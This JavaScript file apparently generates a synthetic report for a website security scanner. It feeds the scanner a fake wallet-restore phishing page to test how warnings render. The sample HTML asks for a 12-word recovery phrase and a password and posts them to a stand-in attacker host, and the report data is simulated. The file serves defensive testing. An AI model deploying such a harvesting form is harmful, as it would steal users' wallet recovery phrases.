// Builds a synthetic report for a FAKE phishing page (never fetched from the internet) to test how warnings render.
import { analyzeHtml, analyzeHeaders, analyzeHsts, analyzePerf, lookalike, score } from '../worker/analyze.js';
const host = 'kallubi-wallet-restore.com', url = 'https://' + host + '/';
const html = '<title>Kallubi Wallet – Restore</title><script src="https://code.jquery.com/jquery-1.12.4.min.js"></script><h1>Verify your wallet: enter your recovery phrase</h1><form action="https://collect.evil.example/p">' +
  Array.from({ length: 12 }, (_, i) => `<input name="word${i + 1}" placeholder="Word ${i + 1}">`).join('') + '<input type="password" name="pw"></form>';
const a = analyzeHtml(html, url, true);
const la = lookalike(host);
const cats = {
  signs: [{ id: 'signs.gsb', status: 'fail', data: { types: ['SOCIAL_ENGINEERING'], urls: [url], expires: new Date(Date.now() + 300000).toISOString(), checked: 1 } },
          { id: 'signs.lookalike', status: la.matches.some(m => ['homoglyph', 'typo', 'subdomain'].includes(m.kind)) ? 'fail' : la.matches.length ? 'warn' : 'pass', data: { matches: la.matches, official: null, unicode: null } },
          { id: 'signs.age', status: 'fail', data: { days: 4, date: '2026-11-26' } }, ...a.items.signs],
  tls: [{ id: 'tls.https', status: 'pass', data: { status: 200 } }, { id: 'tls.cert', status: 'pass', data: { days: 86, until: '2027-02-24', issuer: "Let's Encrypt" } }, analyzeHsts(null, true), ...a.items.tls],
  headers: analyzeHeaders(new Headers({ server: 'nginx/1.18.0', 'set-cookie': 'sid=1; Path=/' }), true),
  content: a.items.content, files: [{ id: 'files.securitytxt', status: 'info', data: {} }],
  dns: [{ id: 'dns.dnssec', status: 'info', data: {} }, { id: 'dns.caa', status: 'info', data: { count: 0 } }, { id: 'dns.ipv6', status: 'info', data: {} }, { id: 'dns.email', status: 'info', data: { mx: false } }],
  perf: analyzePerf({ ttfb: 420, bytes: 2400, encoding: '', redirects: 0, stats: a.stats, cacheControl: null }),
};
const categories = Object.entries(cats).map(([id, items]) => ({ id, items }));
const s = score(categories);
console.log(JSON.stringify({ ok: true, version: 1, demo_note: 'synthetic: Safe Browsing match is simulated', target: { input: url, final: url, host, unicode: null, status: 200, title: a.title, hops: [] }, checked_at: new Date().toISOString(), took_ms: 1830,
  verdict: s.verdict, grade: s.grade, score: s.score, categories, cached: false, remaining: 19, demo: true }));
